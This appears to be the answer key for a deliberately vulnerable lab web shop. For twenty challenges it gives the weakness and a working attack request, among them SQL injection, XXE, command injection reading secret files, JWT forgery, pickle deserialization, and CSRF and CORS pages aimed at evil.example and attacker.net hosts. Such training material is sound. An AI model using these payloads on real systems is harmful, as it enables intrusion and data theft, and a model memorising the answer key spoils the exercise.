# LabShop (medium) - solutions (spoilers)

`$B` = base URL. `$A` = alice JWT from `POST /login {"username":"alice","password":"alice-pass-1"}` (field `token`).
All solutions below were verified against the running container.

## 1. ssrf
Weakness: the blocklist only matches dotted-decimal strings and `ipaddress` literals; other IPv4 spellings that the
resolver accepts (decimal, hex, octal, `0`) pass, and urllib resolves them to 127.0.0.1.
```
GET /fetch?url=http://2130706433:8098/flag        (also http://0x7f000001:8098/flag, http://0177.0.0.1:8098/flag)
```
The preview contains `{"flag": "FLAG{ssrf-...}"}`.

## 2. redirect
Weakness: the check only rejects values starting with `//`. Browsers treat `\` like `/`, so `/\evil.com` is protocol-relative.
```
GET /go?next=/%5Cevil.example
```
`Location: /\evil.example` takes the browser to `evil.example`. The interstitial body shows the flag.

## 3. xss
Weaknesses: the `<script>` removal regex runs once (not until stable), and the CSP `script-src 'self'` allows the
same-origin JSONP endpoint `/api/widget?callback=` (the callback regex accepts `alert`).
```
POST /comments  body=<scr<script>x</script>ipt src="/api/widget?callback=alert"></scr<script>x</script>ipt>
```
After sanitizing, the stored comment is `<script src="/api/widget?callback=alert"></script>`, and `/comments` runs `alert({...})`.
A JSON POST (`Accept: application/json`) returns the flag. An unclosed `<script src=...>` also survives the regex.

## 4. traversal
Weakness: the `..` check runs on the value after one URL decode, but the path is URL-decoded a second time before `open()`.
```
GET /download?file=%252e%252e%252fsecret%252fflag_traversal.txt
```

## 5. sqli
Weakness: quotes are escaped MySQL-style (`\'`). SQLite does not treat backslash as an escape character, so the quote
still ends the string. The keyword filter only blocks `union\s+select`, so `UNION ALL SELECT` passes. `--` is allowed.
```
GET /search?q=') UNION ALL SELECT 1,name,sql,1 FROM sqlite_master--
GET /search?q=') UNION ALL SELECT 1,label,secret,1 FROM internal_vault_7f3a--
```

## 6. idor
Weakness: `/api/notes/<id>` checks the owner, but `/api/notes/export?ids=` only checks the owner of the first row
(lowest id). Admin notes are ids 5-6.
```
GET /api/notes/export?ids=1,5     (as alice)
```

## 7. massassign
Weakness: `role` is rejected by an exact, case-sensitive key check. Column matching is case-insensitive, and SQLite
identifiers are case-insensitive too.
```
PUT /api/profile {"Role":"admin"}     (as bob)
GET /api/admin
```

## 8. jwt
Weakness: the `kid` header selects a key file. `../` is removed once (not recursively), so `....//` becomes `../`.
`/dev/null` gives an empty HMAC key.
```
header  {"alg":"HS256","typ":"JWT","kid":"....//....//....//dev/null"}
payload {"sub":"admin","role":"admin","exp":<now+3600>}
signature = HMAC-SHA256(key=b"", header_b64 + "." + payload_b64)
GET /api/admin/jwt  Authorization: Bearer <forged>
```
(Reading `/app/keys/main.key` through the traversal bug and signing with it also works.)

## 9. otp
Weakness: the attempt counter counts requests, not codes. `code` may be a JSON array (or repeated form fields), and any
matching element is accepted.
```
POST /login/code         {"username":"admin"}
POST /login/code/verify  {"username":"admin","code":["000000","000001",...,"249999"]}   (4 requests cover 000000-999999)
```

## 10. reset
Weakness: `/reset/confirm` is shared with the logged-in "change password" flow. Without a token it only checks that
*some* user is logged in, not that the user is the target.
```
POST /reset/confirm {"username":"admin","password":"pwned-pass-123"}   (as alice)
POST /login {"username":"admin","password":"pwned-pass-123"}            -> "notice": FLAG{reset-...}
```

## 11. upload
Weaknesses: the extension check uses `filename.split('.')[1]` (the first extension). The MIME type comes from the
client, and the magic-byte check only looks at the first bytes. Files are served with a type guessed from the real
(last) extension.
```
POST /api/avatar  multipart: name="file"; filename="a.png.html"; Content-Type: image/png
                  body: GIF89a<script>alert(document.domain)</script>
GET /uploads/<uid>_a.png.html   -> text/html, script runs
```
The upload response contains the flag.

## 12. ssti
Weakness: the greeting template only allows `{name}`, `{date}`, `{site}`. But `{name}` is replaced with the display name
*before* `str.format()` runs, and the display name is not checked for braces (second-order format injection).
The context object `user` is a Python class instance, so `__init__.__globals__` exposes `os`.
```
PUT /api/profile {"display_name":"{user.__init__.__globals__[os].environ[FLAG_SSTI]}"}
GET /greeting?format=json
```

## 13. cmdi
Weaknesses: the host regex uses `re.match` (prefix only), and the metacharacter blocklist does not include newline.
The command runs through `sh -c`.
```
GET /ping?host=localhost%0acat%20/app/secret/flag_cmdi.txt
```

## 14. race
Weakness: check-then-insert without a lock or unique constraint, with a 0.4 s gap between the check and the insert.
```
Send ~12 parallel  POST /api/coupon/redeem {"code":"WELCOME10"}  with the same session, then  GET /api/wallet
```

## 15. logic
Weakness: quantity has an upper bound (10) but no lower bound. Negative quantities lower the total.
```
POST /api/cart {"product_id":5,"qty":1}       (5000)
POST /api/cart {"product_id":4,"qty":-83}     (-4980) -> total 20
POST /api/checkout
```

## 16. cors
Weakness: the origin regex `^https?://([a-z0-9-]+\.)*example\.com` has no end anchor, so
`https://example.com.attacker.net` matches. The response reflects that origin with `Allow-Credentials: true`.
```
GET /api/me/settings  Origin: https://example.com.attacker.net   (with victim cookie)
```
Exploit page on `example.com.attacker.net`: `fetch(B+'/api/me/settings',{credentials:'include'})`.

## 17. csrf
Weaknesses: the CSRF token is only checked if the parameter is present. The handler also accepts GET (query string),
and `SameSite=Lax` cookies are sent on top-level cross-site GET navigations.
```
<a href="$B/api/email?email=attacker@evil.example">   or   location = "$B/api/email?email=attacker@evil.example"
```
The response to a token-less change contains the flag (or: `curl -b token=$A "$B/api/email?email=x@evil.example"`).

## 18. xxe
Weakness: the filter blocks `<!ENTITY name SYSTEM` only. `PUBLIC "id" "uri"` declares an external entity too, and the
SAX parser resolves external general entities (file: URIs).
```
POST /import  Content-Type: application/xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x PUBLIC "a" "file:///app/secret/flag_xxe.txt">]>
<items><item><name>&x;</name><price>1</price></item></items>
```

## 19. deser
Weakness: the cookie is `base64(pickle).hexsig`, and verification compares `expected[:len(sig)]` with `sig`. An empty
signature passes, and the payload is unpickled (so arbitrary code execution is also possible).
```python
data = base64.urlsafe_b64encode(pickle.dumps({"u": "admin", "t": 1})).rstrip(b"=").decode()
GET /session/restore   Cookie: remember=<data>.
```

## 20. ratelimit
Weaknesses: the per-IP limit trusts the first `X-Forwarded-For` value. The per-account limit is keyed on the raw
username, but the user lookup trims whitespace and ignores case. Every attempt uses a new XFF IP and a new username
variant (`"admin"`, `"admin "`, `"Admin"`, ...).
```
for pin in 0000..9999:
  POST /pin-login {"username": "admin" + " "*(pin//4), "pin": pin}   X-Forwarded-For: 10.x.y.z (unique)
```

## Tool-check endpoints
- `/api/orders/<id>`: no owner check (alice can read 3-4).
- `/api/public/orders/<id>`: same data, no auth.
- `/api/admin/stats`: HTTP 200 `{"error":"forbidden"}` for non-admins.
- `/account/email`: changes email, no CSRF token.
- `/api/me`: reflects any `Origin` with `Access-Control-Allow-Credentials: true`.
- JWT: HS256, `Authorization: Bearer` or `token` cookie.
